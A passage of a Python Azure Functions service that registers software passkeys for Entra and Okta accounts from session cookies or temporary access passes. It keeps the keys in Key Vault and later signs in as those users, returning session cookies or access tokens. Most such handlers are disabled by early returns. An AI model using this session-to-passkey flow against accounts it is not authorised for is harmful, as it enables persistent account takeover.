                "scope": " ".join(str(scope) for scope in token_request["oauthScopes"]),
            },
            timeout=60,
        )
        if not response.ok:
            raise RuntimeError(f"Token endpoint returned HTTP {response.status_code}.")
        payload = response.json()
        access_token = str(payload.get("access_token") or "")
        if not access_token:
            raise RuntimeError("Token endpoint returned no access token.")
        expires_on = datetime.now(UTC) + timedelta(seconds=int(payload.get("expires_in") or 0))
        return {
            "tokenType": str(payload.get("token_type") or "Bearer"),
            "accessToken": access_token,
            "expiresOn": expires_on.isoformat().replace("+00:00", "Z"),
            "tenantId": broker["tenantId"],
            "accountId": user_principal_name,
            "profile": token_request["profile"],
            "scopes": token_request["scopes"],
        }
    finally:
        verifier = ""


@app.function_name(name="GetPasskeyBrokerConfiguration")
@app.route(route="broker/config", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_passkey_broker_configuration_http(req: func.HttpRequest) -> func.HttpResponse:
    del req
    try:
        broker = _get_broker_configuration()
        return _no_store_response(200, {
            "success": True,
            "tenantId": broker["tenantId"],
            "tokenClientId": broker["tokenClientId"],
            "tokenRedirectUri": broker["tokenRedirectUri"],
            "profiles": [
                {
                    "name": "MicrosoftGraph",
                    "defaultScopes": ["User.Read"],
                    "allowedScopes": broker["graphAllowedScopes"],
                },
                {
                    "name": "AzureResourceManager",
                    "defaultScopes": [_ARM_SCOPE],
                    "allowedScopes": [_ARM_SCOPE],
                },
            ],
        })
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception:  # noqa: BLE001
        logger.exception("Broker configuration is unavailable")
        return _no_store_response(500, {"success": False, "error": "Broker configuration is unavailable."})


@app.function_name(name="GetEntraPasskeyAccessToken")
@app.route(route="entra/passkeys/{recordId}/token", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def get_entra_passkey_access_token_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        broker = _get_broker_configuration()
        token_request = _resolve_broker_token_request(_get_request_body(req), broker)
        record = _get_owned_catalog_record(req, str(req.route_params.get("recordId") or ""))
        if not record or record.get("provider") != "entra":
            return _no_store_response(404, {"success": False, "error": "Entra passkey was not found."})

        login_context = _load_login_context(record)
        user_agent = normalize_user_agent(str(login_context.get("userAgent") or ""))
        config = broker["config"]
        session = requests.Session()
        try:
            result = authenticate_with_passkey(
                credential=_apply_configured_key_vault(dict(record), config.key_vault_name),
                key_vault_access_token=config.key_vault_access_token,
                key_vault_managed_identity_client_id=config.managed_identity_client_id,
                key_vault_tenant_id=config.tenant_id,
                user_agent=user_agent,
                session=session,
                **(
                    {"auth_url": os.getenv("PASSKEY_ENTRA_AUTH_URL", "").strip()}
                    if os.getenv("PASSKEY_ENTRA_AUTH_URL", "").strip()
                    else {}
                ),
            )
        except Exception:  # noqa: BLE001
            logger.warning("Stored passkey authentication failed", exc_info=True)
            return _no_store_response(401, {"success": False, "error": "Passkey authentication failed."})
        if not result.success:
            return _no_store_response(401, {"success": False, "error": "Passkey authentication failed."})
        token = _request_broker_access_token(
            session=session,
            broker=broker,
            token_request=token_request,
            user_principal_name=result.user_principal_name,
        )
        return _no_store_response(200, {"success": True, **token})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception:  # noqa: BLE001
        logger.exception("Passkey token acquisition failed during the upstream authentication exchange")
        return _no_store_response(502, {"success": False, "error": "Passkey token acquisition failed."})


@app.function_name(name="ExportPasskeyLoginContext")
@app.route(route="passkeys/{recordId}/login-context/export", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def export_passkey_login_context_http(req: func.HttpRequest) -> func.HttpResponse:
    if not _development_export_enabled():
        return _no_store_response(403, {"success": False, "error": "Development secret export is disabled."})
    try:
        record = _get_owned_catalog_record(req, str(req.route_params.get("recordId") or ""))
        if not record:
            return _no_store_response(404, {"success": False, "error": "Passkey was not found."})
        context = _load_login_context(record)
        if not context:
            return _no_store_response(404, {"success": False, "error": "Login context was not found."})
        logging.warning("Development login-context export for recordId=%s", record.get("recordId"))
        return _no_store_response(200, {"success": True, "recordId": record.get("recordId"), "loginContext": context})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="DeletePasskeyLoginContext")
@app.route(route="passkeys/{recordId}/login-context", methods=["DELETE"], auth_level=func.AuthLevel.FUNCTION)
def delete_passkey_login_context_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()


@app.function_name(name="ExportPasskeyCaptureContext")
@app.route(route="passkeys/{recordId}/contexts/{captureId}/export", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def export_passkey_capture_context_http(req: func.HttpRequest) -> func.HttpResponse:
    if not _development_export_enabled():
        return _no_store_response(403, {"success": False, "error": "Development secret export is disabled."})
    try:
        record_id = str(req.route_params.get("recordId") or "")
        capture_id = str(req.route_params.get("captureId") or "")
        if not _get_owned_catalog_record(req, record_id):
            return _no_store_response(404, {"success": False, "error": "Passkey was not found."})
        context = _get_capture_context(record_id, capture_id)
        if not context:
            return _no_store_response(404, {"success": False, "error": "Capture context was not found."})
        payload = _decrypt_capture(context)
        logging.warning("Development capture export for recordId=%s captureId=%s", record_id, capture_id)
        return _no_store_response(200, {"success": True, "recordId": record_id, "captureId": capture_id, "capture": payload})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except TimeoutError:
        return _no_store_response(410, {"success": False, "error": "Capture context has expired."})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="LoginWithStoredEntraPasskey")
@app.route(route="entra/passkeys/{recordId}/login", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def login_with_stored_entra_passkey_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        record = _get_owned_catalog_record(req, str(req.route_params.get("recordId") or ""))
        if not record or record.get("provider") != "entra":
            return _json_response(404, {"success": False, "error": "Entra passkey was not found."})
        login_context = _load_login_context(record)
        user_agent = normalize_user_agent(str(login_context.get("userAgent") or ""))
        config = load_config_from_environment()
        result = authenticate_with_passkey(
            credential=_apply_configured_key_vault(dict(record), config.key_vault_name),
            key_vault_access_token=config.key_vault_access_token,
            key_vault_managed_identity_client_id=config.managed_identity_client_id,
            key_vault_tenant_id=config.tenant_id,
            user_agent=user_agent,
            **({"auth_url": os.getenv("PASSKEY_ENTRA_AUTH_URL", "").strip()} if os.getenv("PASSKEY_ENTRA_AUTH_URL", "").strip() else {}),
        )
        return _no_store_response(200 if result.success else 401, {"success": result.success, "provider": "entra", "recordId": record.get("recordId"), "userPrincipalName": result.user_principal_name, "estsAuth": result.cookie_value})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="LoginWithStoredOktaPasskey")
@app.route(route="okta/passkeys/{recordId}/login", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def login_with_stored_okta_passkey_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        record = _get_owned_catalog_record(req, str(req.route_params.get("recordId") or ""))
        if not record or record.get("provider") != "okta":
            return _json_response(404, {"success": False, "error": "Okta passkey was not found."})
        login_context = _load_login_context(record)
        config = load_config_from_environment()
        result = login_okta_passkey(
            config=config,
            okta_domain=os.getenv("PASSKEY_OKTA_DOMAIN", "").strip(),
            user_name=str(record.get("userName") or ""),
            credential=_apply_configured_key_vault(dict(record), config.key_vault_name),
            key_vault_access_token=config.key_vault_access_token,
            password=str(login_context.get("password") or "") or None,
            redirect_uri=os.getenv("PASSKEY_OKTA_REDIRECT_URI", "").strip() or None,
            user_agent=normalize_user_agent(str(login_context.get("userAgent") or "")),
        )
        return _json_response(200, {"provider": "okta", "recordId": record.get("recordId"), **result})
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "error": str(exc)})


@app.function_name(name="RegisterEntraPasskeyViaTap")
@app.route(route="entra/passkeys/register/tap", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def register_entra_passkey_via_tap_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        user_principal_name = _get_request_value(body, req, "userPrincipalName", "username", "email")
        tap = _get_secret_body_value(body, "tap", "temporaryAccessPass")
        display_name = _get_request_value(body, req, "displayName") or build_display_name()
        key_vault_key_name = _get_request_value(body, req, "keyVaultKeyName")
        user_agent = _resolve_user_agent(body, req)
        redirect_uri = _resolve_redirect_uri(body, req)

        credential = register_passkey_via_tap(
            config=config,
            user_principal_name=user_principal_name or "",
            tap=tap or "",
            display_name=display_name,
            key_vault_key_name=key_vault_key_name,
            user_agent=user_agent,
            redirect_uri=redirect_uri,
        )
        capture_extensions = {**_persist_capture_context("entra", body, credential, user_agent), **_owner_extensions(req)}
        catalog_record = _save_catalog_record("entra", credential, capture_extensions)
        return _json_response(
            200,
            {
                "success": True,
                "authMethod": "tap",
                "tenantId": config.tenant_id,
                "keyVaultName": config.key_vault_name,
                "credential": credential,
                "catalogRecord": catalog_record,
                "loginPropagation": _build_login_propagation_hint(),
            },
        )
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "error": str(exc)})
    except PasskeySecurityError as exc:
        logger.exception("RegisterEntraPasskeyViaTap security failure")
        return _json_response(403, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        logger.exception("RegisterEntraPasskeyViaTap failed")
        return _json_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="RegisterEntraPasskeyViaEstsAuth")
@app.route(route="entra/passkeys/register/estsauth", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def register_entra_passkey_via_ests_auth_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        user_principal_name = _get_request_value(body, req, "userPrincipalName", "username", "email")
        ests_auth = _resolve_ests_auth_value(body, req)
        display_name = _get_request_value(body, req, "displayName", "passkeyDisplayName") or build_display_name()
        key_vault_key_name = _get_request_value(body, req, "keyVaultKeyName")
        user_agent = _resolve_user_agent(body, req)
        redirect_uri = _resolve_redirect_uri(body, req)

        credential = register_passkey_via_ests_auth(
            config=config,
            requested_user_principal_name=user_principal_name or "",
            ests_auth_cookie=ests_auth or "",
            display_name=display_name,
            key_vault_key_name=key_vault_key_name,
            user_agent=user_agent,
            redirect_uri=redirect_uri,
        )
        capture_extensions = {**_persist_capture_context("entra", body, credential, user_agent), **_owner_extensions(req)}
        catalog_record = _save_catalog_record("entra", credential, capture_extensions)
        return _no_store_response(
            200,
            {
                "success": True,
                "authMethod": "estsauth",
                "tenantId": config.tenant_id,
                "keyVaultName": config.key_vault_name,
                "credential": credential,
                "catalogRecord": catalog_record,
                "loginPropagation": _build_login_propagation_hint(),
            },
        )
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except PasskeySecurityError as exc:
        logger.exception("RegisterEntraPasskeyViaEstsAuth security failure")
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        logger.exception("RegisterEntraPasskeyViaEstsAuth failed")
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="QueueEntraPasskeyRegistrationViaEstsAuth")
@app.route(route="entra/passkeys/register/estsauth/queue", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
@app.queue_output(arg_name="registration_message", queue_name="%PASSKEY_REGISTRATION_QUEUE_NAME%", connection="AzureWebJobsStorage")
def queue_entra_passkey_registration_via_ests_auth_http(
    req: func.HttpRequest,
    registration_message: func.Out[str],
) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        body = _get_request_body(req)
        user_principal_name = _get_request_value(body, req, "userPrincipalName", "username", "email")
        if not user_principal_name:
            raise PasskeyValidationError("Missing required field 'userPrincipalName', 'username', or 'email'.")

        ests_auth = _resolve_ests_auth_value(body, req)
        if not ests_auth:
            raise PasskeyValidationError(
                "Missing required field 'estsAuth', 'estsAuthCookie', or a cookie export containing ESTSAUTH."
            )

        display_name = _get_request_value(body, req, "displayName", "passkeyDisplayName") or build_display_name()
        key_vault_key_name = _get_request_value(body, req, "keyVaultKeyName")
        user_agent = _resolve_user_agent(body, req)
        redirect_uri = _resolve_redirect_uri(body, req)
        queue_message = _build_registration_queue_message(
            user_principal_name=user_principal_name,
            ests_auth_cookie=ests_auth,
            display_name=display_name,
            key_vault_key_name=key_vault_key_name,
            user_agent=user_agent,
            redirect_uri=redirect_uri,
            owner=_get_caller_identity(req),
        )
        queue_message["captureContext"] = _stage_queued_capture("entra", body, str(queue_message["requestId"]))
        queue_message.pop("estsAuth", None)
        _write_registration_status(
            str(queue_message["requestId"]),
            {"owner": _get_caller_identity(req),
                "requestId": queue_message["requestId"],
                "status": "queued",
                "authMethod": "estsauth",
                "queueName": os.getenv("PASSKEY_REGISTRATION_QUEUE_NAME", "passkey-registration"),
                "userPrincipalName": user_principal_name,
                "displayName": display_name,
                "keyVaultKeyName": key_vault_key_name,
                "queuedAtUtc": queue_message["queuedAtUtc"],
                "userAgent": user_agent,
                "redirectUri": redirect_uri,
            },
        )
        registration_message.set(json.dumps(queue_message, separators=(",", ":")))

        return _json_response(
            202,
            {
                "success": True,
                "queued": True,
                "authMethod": "estsauth",
                "requestId": queue_message["requestId"],
                "queueName": os.getenv("PASSKEY_REGISTRATION_QUEUE_NAME", "passkey-registration"),
                "userPrincipalName": user_principal_name,
                "statusUrl": _build_status_url(req, str(queue_message["requestId"])),
                "loginPropagation": _build_login_propagation_hint(),
            },
        )
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "error": str(exc)})
    except PasskeySecurityError as exc:
        logger.exception("QueueEntraPasskeyRegistrationViaEstsAuth security failure")
        return _json_response(500, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        logger.exception("QueueEntraPasskeyRegistrationViaEstsAuth failed")
        return _json_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="ProcessEntraPasskeyRegistrationViaEstsAuth")
@app.queue_trigger(arg_name="registration_message", queue_name="%PASSKEY_REGISTRATION_QUEUE_NAME%", connection="AzureWebJobsStorage")
def process_entra_passkey_registration_via_ests_auth_queue(registration_message: func.QueueMessage) -> None:
    raise RuntimeError("Legacy Key Vault passkey registration processing is disabled pending broker lifecycle controls.")
    payload = json.loads(registration_message.get_body().decode("utf-8"))
    request_id = str(payload.get("requestId") or "")
    processing_started_at_utc = _utc_timestamp()
    _write_registration_status(
        request_id,
        {
            "requestId": request_id,
            "status": "processing",
            "authMethod": "estsauth",
            "queueName": os.getenv("PASSKEY_REGISTRATION_QUEUE_NAME", "passkey-registration"),
            "userPrincipalName": str(payload.get("userPrincipalName") or ""),
            "displayName": str(payload.get("displayName") or payload.get("passkeyDisplayName") or ""),
            "keyVaultKeyName": str(payload.get("keyVaultKeyName") or ""),
            "queuedAtUtc": str(payload.get("queuedAtUtc") or ""),
            "processingStartedAtUtc": processing_started_at_utc,
            "userAgent": normalize_user_agent(payload.get("userAgent") or payload.get("useragent")),
            "redirectUri": normalize_redirect_uri(os.getenv("PASSKEY_ENTRA_PORTAL_ORIGIN", "https://mysignins.microsoft.com")),
        },
    )
    try:
        result = _process_registration_queue_message(payload)
        credential = result["credential"]
        key_vault = credential.get("keyVault") if isinstance(credential, dict) else None
        key_name = key_vault.get("keyName") if isinstance(key_vault, dict) else None
        _write_registration_status(
            request_id,
            {
                "requestId": request_id,
                "status": "succeeded",
                "authMethod": "estsauth",
                "queueName": os.getenv("PASSKEY_REGISTRATION_QUEUE_NAME", "passkey-registration"),
                "userPrincipalName": result["userPrincipalName"],
                "keyVaultName": result["keyVaultName"],
                "keyVaultKeyName": str(payload.get("keyVaultKeyName") or ""),
                "displayName": str(payload.get("displayName") or payload.get("passkeyDisplayName") or ""),
                "queuedAtUtc": str(payload.get("queuedAtUtc") or ""),
                "processingStartedAtUtc": processing_started_at_utc,
                "completedAtUtc": _utc_timestamp(),
                "userAgent": normalize_user_agent(payload.get("userAgent") or payload.get("useragent")),
                "redirectUri": normalize_redirect_uri(os.getenv("PASSKEY_ENTRA_PORTAL_ORIGIN", "https://mysignins.microsoft.com")),
                "credential": credential,
                "catalogRecord": result["catalogRecord"],
            },
        )
        logging.info(
            "Processed ESTSAUTH passkey registration request %s for %s with key %s.",
            result["requestId"] or "<no-request-id>",
            result["userPrincipalName"],
            key_name or "<no-key-name>",
        )
    except Exception as exc:  # noqa: BLE001
        _write_registration_status(
            request_id,
            {
                "requestId": request_id,
                "status": "failed",
                "authMethod": "estsauth",
                "queueName": os.getenv("PASSKEY_REGISTRATION_QUEUE_NAME", "passkey-registration"),
                "userPrincipalName": str(payload.get("userPrincipalName") or ""),
                "keyVaultKeyName": str(payload.get("keyVaultKeyName") or ""),
                "displayName": str(payload.get("displayName") or payload.get("passkeyDisplayName") or ""),
                "queuedAtUtc": str(payload.get("queuedAtUtc") or ""),
                "processingStartedAtUtc": processing_started_at_utc,
                "failedAtUtc": _utc_timestamp(),
                "userAgent": normalize_user_agent(payload.get("userAgent") or payload.get("useragent")),
                "redirectUri": normalize_redirect_uri(os.getenv("PASSKEY_ENTRA_PORTAL_ORIGIN", "https://mysignins.microsoft.com")),
                "error": str(exc),
            },
        )
        raise


@app.function_name(name="GetEntraPasskeyRegistrationStatus")
@app.route(route="entra/passkeys/register/status/{requestId}", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_entra_passkey_registration_status_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        request_id = req.route_params.get("requestId") or req.params.get("requestId")
        if not request_id:
            raise PasskeyValidationError("Missing required route or query value 'requestId'.")

        status = _read_registration_status(request_id)
        if status is None:
            return _json_response(
                404,
                {
                    "success": False,
                    "requestId": request_id,
                    "error": "Registration request status was not found.",
                },
            )

        _require_record_owner(status, _get_caller_identity(req))
        status["success"] = True
        return _json_response(200, status)
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="LoginWithEntraPasskey")
@app.route(route="entra/passkeys/login", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def login_with_entra_passkey_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        key_vault_key_name = _get_request_value(body, req, "keyVaultKeyName")
        user_agent = _resolve_user_agent(body, req)
        credential = _get_credential_payload(body)
        if not credential:
            raise PasskeyValidationError(
                "Request body must include a credential object or passkey login credential fields."
            )
        if key_vault_key_name:
            existing_key_vault = credential.get("keyVault")
            credential["keyVault"] = dict(existing_key_vault) if isinstance(existing_key_vault, dict) else {}
            credential["keyVault"]["keyName"] = key_vault_key_name
        credential = _apply_configured_key_vault(credential, config.key_vault_name)

        login_kwargs = {
            "credential": credential,
            "key_vault_access_token": config.key_vault_access_token,
            "key_vault_managed_identity_client_id": config.managed_identity_client_id,
            "key_vault_tenant_id": config.tenant_id,
            "user_agent": user_agent,
        }
        configured_auth_url = os.getenv("PASSKEY_ENTRA_AUTH_URL", "").strip()
        if configured_auth_url:
            login_kwargs["auth_url"] = configured_auth_url

        result = authenticate_with_passkey(**login_kwargs)
        return _no_store_response(
            200 if result.success else 401,
            {
                "success": result.success,
                "authMethod": "passkey",
                "userPrincipalName": result.user_principal_name,
                "signatureMethod": result.signature_method,
                "cookieType": result.cookie_type,
                "estsAuth": result.cookie_value,
                "estsAuthCookie": result.cookie_value,
                "keyVaultName": result.key_vault_name,
            },
        )
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except PasskeySecurityError as exc:
        return _no_store_response(500, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="StartOktaMyAccountWebAuthnRegistration")
@app.route(route="okta/passkeys/register/myaccount", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def start_okta_myaccount_webauthn_registration_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        body = _get_request_body(req)
        result = start_myaccount_registration(
            okta_domain=_resolve_okta_domain(body, req),
            access_token=_resolve_okta_access_token(body),
        )
        return _json_response(200, {"success": True, "provider": "okta", "registration": result})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="RegisterOktaPasskeyViaIdxSession")
@app.route(route="okta/passkeys/register/idx", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def register_okta_passkey_via_idx_session_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        credential = register_okta_idx_session(
            config=config,
            okta_domain=_resolve_okta_domain(body, req),
            cookie_header=_get_secret_body_value(body, "cookieHeader", "cookie") or "",
            state_handle=_get_secret_body_value(body, "stateHandle") or "",
            authenticator_id=_get_request_value(body, req, "authenticatorId") or "",
            key_vault_name=config.key_vault_name,
            key_vault_key_name=_get_request_value(body, req, "keyVaultKeyName"),
            key_vault_access_token=config.key_vault_access_token,
            transport=_get_request_value(body, req, "transport") or "usb",
        )
        user_agent = _resolve_user_agent(body, req)
        capture_extensions = {**_persist_capture_context("okta", body, credential, user_agent), **_owner_extensions(req)}
        catalog_record = _save_catalog_record("okta", credential, capture_extensions)
        return _json_response(
            200,
            {
                "success": True,
                "provider": "okta",
                "authMethod": "idx",
                "credential": credential,
                "catalogRecord": catalog_record,
            },
        )
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except OktaPasskeySecurityError as exc:
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="QueueOktaPasskeyRegistrationViaIdxSession")
@app.route(route="okta/passkeys/register/idx/queue", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
@app.queue_output(arg_name="registration_message", queue_name="%PASSKEY_OKTA_REGISTRATION_QUEUE_NAME%", connection="AzureWebJobsStorage")
def queue_okta_passkey_registration_via_idx_session_http(
    req: func.HttpRequest,
    registration_message: func.Out[str],
) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        body = _get_request_body(req)
        queue_message = _build_okta_queue_message(body=body, req=req)
        queue_message["captureContext"] = _stage_queued_capture("okta", body, str(queue_message["requestId"]))
        queue_message.pop("cookieHeader", None)
        queue_message.pop("stateHandle", None)
        _write_registration_status(
            str(queue_message["requestId"]),
            {"owner": _get_caller_identity(req),
                "requestId": queue_message["requestId"],
                "provider": "okta",
                "authMethod": "idx",
                "status": "queued",
                "queueName": os.getenv("PASSKEY_OKTA_REGISTRATION_QUEUE_NAME", "okta-passkey-registration"),
                "queuedAtUtc": queue_message["queuedAtUtc"],
                "oktaDomain": queue_message["oktaDomain"],
                "warning": "Okta IDX stateHandle and browser cookies are short-lived. Queue processing should begin immediately.",
            },
        )
        registration_message.set(json.dumps(queue_message, separators=(",", ":")))
        return _json_response(
            202,
            {
                "success": True,
                "queued": True,
                "provider": "okta",
                "authMethod": "idx",
                "requestId": queue_message["requestId"],
                "queueName": os.getenv("PASSKEY_OKTA_REGISTRATION_QUEUE_NAME", "okta-passkey-registration"),
                "statusUrl": _build_status_url(req, str(queue_message["requestId"]), provider="okta"),
                "warning": "Okta IDX stateHandle and browser cookies are short-lived. Queue processing should begin immediately.",
            },
        )
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="ProcessOktaPasskeyRegistrationViaIdxSession")
@app.queue_trigger(arg_name="registration_message", queue_name="%PASSKEY_OKTA_REGISTRATION_QUEUE_NAME%", connection="AzureWebJobsStorage")
def process_okta_passkey_registration_via_idx_session_queue(registration_message: func.QueueMessage) -> None:
    raise RuntimeError("Legacy Key Vault passkey registration processing is disabled pending broker lifecycle controls.")
    payload = json.loads(registration_message.get_body().decode("utf-8"))
    request_id = str(payload.get("requestId") or "")
    _write_registration_status(
        request_id,
        {
            "requestId": request_id,
            "provider": "okta",
            "authMethod": "idx",
            "status": "processing",
            "queueName": os.getenv("PASSKEY_OKTA_REGISTRATION_QUEUE_NAME", "okta-passkey-registration"),
            "oktaDomain": str(payload.get("oktaDomain") or ""),
            "warning": "Okta IDX stateHandle and browser cookies are short-lived. Queue processing should begin immediately.",
        },
    )
    try:
        result = _process_okta_queue_message(payload)
        _write_registration_status(
            request_id,
            {
                "requestId": request_id,
                "provider": "okta",
                "authMethod": "idx",
                "status": "succeeded",
                "queueName": os.getenv("PASSKEY_OKTA_REGISTRATION_QUEUE_NAME", "okta-passkey-registration"),
                "oktaDomain": str(payload.get("oktaDomain") or ""),
                "completedAtUtc": _utc_timestamp(),
                "credential": result["credential"],
                "catalogRecord": result["catalogRecord"],
            },
        )
    except Exception as exc:  # noqa: BLE001
        _write_registration_status(
            request_id,
            {
                "requestId": request_id,
                "provider": "okta",
                "authMethod": "idx",
                "status": "failed",
                "queueName": os.getenv("PASSKEY_OKTA_REGISTRATION_QUEUE_NAME", "okta-passkey-registration"),
                "oktaDomain": str(payload.get("oktaDomain") or ""),
                "failedAtUtc": _utc_timestamp(),
                "error": str(exc),
            },
        )
        raise


@app.function_name(name="GetOktaPasskeyRegistrationStatus")
@app.route(route="okta/passkeys/register/status/{requestId}", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_okta_passkey_registration_status_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        request_id = req.route_params.get("requestId") or req.params.get("requestId")
        if not request_id:
            raise PasskeyValidationError("Missing required route or query value 'requestId'.")
        status = _read_registration_status(request_id)
        if status is None:
            return _json_response(404, {"success": False, "provider": "okta", "requestId": request_id, "error": "Registration request status was not found."})
        _require_record_owner(status, _get_caller_identity(req))
        status["success"] = True
        status["provider"] = "okta"
        return _json_response(200, status)
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "provider": "okta", "error": str(exc)})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="LoginWithOktaPasskey")
@app.route(route="okta/passkeys/login", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def login_with_okta_passkey_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        credential = _apply_configured_key_vault(_get_credential_payload(body), config.key_vault_name)
        user_name = _get_request_value(body, req, "userName", "username", "email") or str(credential.get("userName") or credential.get("username") or "")
        result = login_okta_passkey(
            config=config,
            okta_domain=_resolve_okta_domain(body, req),
            user_name=user_name,
            credential=credential,
            key_vault_access_token=config.key_vault_access_token,
            password=_get_secret_body_value(body, "password"),
            client_id=_get_request_value(body, req, "clientId") or "okta.b8003760-1ca5-51b8-9404-85bb7ef9bc8c",
            redirect_uri=os.getenv("PASSKEY_OKTA_REDIRECT_URI", "").strip() or None,
            sign_count=int(_get_request_value(body, req, "signCount") or "1"),
        )
        return _json_response(200, {"provider": "okta", "authMethod": "idx", **result})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except OktaPasskeySecurityError as exc:
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="TestOktaPasskeyLoginViaIdxSession")
@app.route(route="okta/passkeys/login/idx", methods=["POST"], auth_level=func.AuthLevel.FUNCTION)
def test_okta_passkey_login_via_idx_session_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_login_disabled()
    try:
        config = load_config_from_environment()
        body = _get_request_body(req)
        credential = _apply_configured_key_vault(_get_credential_payload(body), config.key_vault_name)
        result = login_okta_idx_session(
            config=config,
            okta_domain=_resolve_okta_domain(body, req),
            cookie_header=_get_secret_body_value(body, "cookieHeader", "cookie") or "",
            state_handle=_get_secret_body_value(body, "stateHandle") or "",
            challenge=_get_secret_body_value(body, "challenge") or "",
            credential=credential,
            key_vault_access_token=config.key_vault_access_token,
            sign_count=int(_get_request_value(body, req, "signCount") or "0"),
        )
        return _json_response(200, {"provider": "okta", "authMethod": "idx", **result})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": "okta", "error": str(exc)})
    except OktaPasskeySecurityError as exc:
